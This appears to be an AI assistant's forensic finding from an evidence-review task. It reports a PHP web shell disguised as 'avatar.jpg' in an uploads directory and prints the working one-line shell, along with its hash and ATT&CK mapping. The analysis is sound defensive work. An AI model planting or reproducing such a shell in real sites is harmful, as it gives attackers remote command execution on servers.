There it is.

**Yes** — there is a web shell under the web root.

**Path:** `www1/uploads/avatar.jpg`

**Contents:** `<?php system($_GET["c"]); ?>`

This is a classic PHP web shell disguised with a `.jpg` extension and placed in the `uploads/` directory. It accepts arbitrary OS commands via the `c` GET parameter and executes them through `system()`. Despite the innocent-looking image filename, the file is only 29 bytes and contains no image data whatsoever — just the PHP one-liner.

| Detail | Value |
|---|---|
| **Full path** | `${EVIDENCE}/www1/uploads/avatar.jpg` |
| **SHA-256** | `ec409e094c956fafda5ed49a25f0f18ba51d72f5988ee33b4871a4c74b486d76` |
| **Size** | 29 bytes |
| **Type** | PHP command shell (MITRE ATT&CK T1505.003 — Web Shell) |
| **Mechanism** | `system($_GET["c"])` — executes OS commands from query string |
